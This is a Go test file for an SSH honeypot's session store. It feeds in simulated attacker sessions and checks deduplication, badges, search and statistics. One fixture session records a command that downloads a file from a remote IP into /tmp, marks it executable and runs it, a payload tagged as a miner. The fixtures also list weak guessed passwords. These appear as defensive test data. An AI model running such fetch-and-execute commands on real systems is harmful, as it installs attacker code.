package store

import (
	"context"
	"slices"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestIngestAlterEgosSearchStatsAndAwards(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	defer st.Close()

	now := time.Now().UTC().Truncate(time.Second)

	// Session 1: Adaptive bot hits Debian RISC-V and runs a 4-command blitz.
	s1ID, h1, new1, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-de",
		SID:           "aaa111",
		Env:           "debian-riscv",
		Hostname:      "rv64-01",
		OS:            "Debian GNU/Linux 13",
		Arch:          "riscv64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40001",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     now,
		EndTime:       now.Add(12 * time.Second),
		LLMCalls:      2,
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "uname -a", Output: "Linux rv64-01 6.12 riscv64\n", ExitCode: 0},
			{TS: now.Add(time.Second), Kind: "cmd", Input: "cat /proc/cpuinfo", Output: "hart: 0\n", ExitCode: 0},
			{TS: now.Add(2 * time.Second), Kind: "cmd", Input: "wget http://198.51.100.7/x -O /tmp/.x", Output: "saved\n", ExitCode: 0},
			{TS: now.Add(3 * time.Second), Kind: "cmd", Input: "chmod +x /tmp/.x && /tmp/.x", Output: "Exec format error\n", ExitCode: 126},
		},
		Samples: []ingest.Sample{
			{
				TS:      now.Add(2 * time.Second),
				SHA256:  "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
				Size:    4096,
				Op:      "write",
				Path:    "/tmp/.x",
				Command: "wget http://198.51.100.7/x -O /tmp/.x",
				Verdict: `{"status":"analyzed","severity":"hostile","reason":"ELF miner"}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest s1: %v", err)
	}
	if !new1 {
		t.Fatalf("expected s1 to be a new species")
	}

	// Re-ingesting s1 must be idempotent.
	dupID, dupH, dupNew, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "sensor-de",
		SID:    "aaa111",
	})
	if err != nil || dupID != s1ID || dupH != h1 || dupNew {
		t.Fatalf("duplicate ingest mismatch: id=%s h=%s new=%v err=%v", dupID, dupH, dupNew, err)
	}

	// Session 2: Same IP + same SSH client hits Solaris SPARC, runs uname -a, panics & leaves!
	s2ID, h2, new2, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-sol",
		SID:           "bbb222",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40002",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.2:22",
		StartTime:     now.Add(5 * time.Minute),
		EndTime:       now.Add(5*time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(5 * time.Minute), Kind: "cmd", Input: "uname -a", Output: "SunOS sparky-t4 5.11 sun4v\n", ExitCode: 0},
		},
	})
	if err != nil {
		t.Fatalf("ingest s2: %v", err)
	}
	if !new2 || h1 == h2 {
		t.Fatalf("expected distinct personality for Solaris panic-quit: h1=%s h2=%s new2=%v", h1, h2, new2)
	}

	// Session 3: Same IP hits Haiku too -> triggers WORLD-TOURIST.
	s3ID, _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-haiku",
		SID:           "ccc333",
		Env:           "haiku",
		Hostname:      "shredder",
		OS:            "Haiku R1/beta5",
		Arch:          "x86_64",
		User:          "user",
		AuthMethod:    "password",
		Password:      "ArtisanalUnique2026!",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40003",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.3:22",
		StartTime:     now.Add(10 * time.Minute),
		EndTime:       now.Add(10*time.Minute + 3*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(10 * time.Minute), Kind: "cmd", Input: "apt-get update", Output: "bash: apt-get: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest s3: %v", err)
	}

	// Verify CHAMELEON + OS-SNOB on s2, and WORLD-TOURIST on s3.
	gotS2, err := st.GetSession(ctx, s2ID)
	if err != nil {
		t.Fatalf("get s2: %v", err)
	}
	if !slices.Contains(gotS2.Badges, "CHAMELEON") || !slices.Contains(gotS2.Badges, "OS-SNOB") {
		t.Fatalf("expected CHAMELEON and OS-SNOB on s2, got %v", gotS2.Badges)
	}
	gotS3, err := st.GetSession(ctx, s3ID)
	if err != nil {
		t.Fatalf("get s3: %v", err)
	}
	if !slices.Contains(gotS3.Badges, "WORLD-TOURIST") {
		t.Fatalf("expected WORLD-TOURIST on s3, got %v", gotS3.Badges)
	}

	// Verify alter-ego link between h1 and h2 (plus h3 on Haiku).
	p1, err := st.GetPersonality(ctx, h1)
	if err != nil {
		t.Fatalf("get p1: %v", err)
	}
	foundH2 := false
	for _, ae := range p1.AlterEgos {
		if ae.OtherHash == h2 {
			foundH2 = true
		}
	}
	if !foundH2 || len(p1.AlterEgos) < 2 {
		t.Fatalf("expected alter ego link %s -> %s (and Haiku), got %+v", h1, h2, p1.AlterEgos)
	}

	// Verify FTS5 search.
	found, err := st.ListSessions(ctx, SessionFilter{Query: "sun4v"})
	if err != nil {
		t.Fatalf("fts search: %v", err)
	}
	if len(found) != 1 || found[0].ID != s2ID {
		t.Fatalf("expected FTS match on s2 (%s), got %d results", s2ID, len(found))
	}

	// Verify batch auth ingestion + idempotency.
	n, err := st.IngestAuthBatch(ctx, &ingest.AuthBatch{
		Sensor:   "sensor-sol",
		Hostname: "sparky-t4",
		OS:       "Oracle Solaris 11.2",
		Attempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now, RemoteIP: "198.51.100.1", User: "root", Method: "password", Secret: "toor", Accepted: false},
			{LocalID: 2, TS: now, RemoteIP: "198.51.100.1", User: "root", Method: "password", Secret: "123456", Accepted: false},
		},
	})
	if err != nil || n != 2 {
		t.Fatalf("ingest auth batch: n=%d err=%v", n, err)
	}
	n2, err := st.IngestAuthBatch(ctx, &ingest.AuthBatch{
		Sensor:   "sensor-sol",
		Hostname: "sparky-t4",
		OS:       "Oracle Solaris 11.2",
		Attempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now, RemoteIP: "198.51.100.1", User: "root", Method: "password", Secret: "toor", Accepted: false},
		},
	})
	if err != nil || n2 != 0 {
		t.Fatalf("expected duplicate auth batch to insert 0, got n=%d err=%v", n2, err)
	}

	// Verify suspect dossier, stats, awards, and diff pair.
	suspect, err := st.GetSuspect(ctx, "203.0.113.42")
	if err != nil {
		t.Fatalf("get suspect: %v", err)
	}
	if len(suspect.PassportOSes) != 3 || len(suspect.MoodSwings) != 3 {
		t.Fatalf("expected 3 passport OSes & 3 mood swings, got %+v", suspect)
	}

	stats, err := st.GetStats(ctx)
	if err != nil {
		t.Fatalf("get stats: %v", err)
	}
	if stats.TotalSessions != 3 || len(stats.TopCreds) == 0 || len(stats.TopMissingCmds) == 0 {
		t.Fatalf("unexpected stats: %+v", stats)
	}

	awards, err := st.GetAwards(ctx)
	if err != nil || len(awards) == 0 {
		t.Fatalf("expected awards, got %d err=%v", len(awards), err)
	}

	left, right, err := st.FindDiffPair(ctx, h1)
	if err != nil || left == nil || right == nil {
		t.Fatalf("expected diff pair across OSes, got left=%v right=%v err=%v", left, right, err)
	}
}
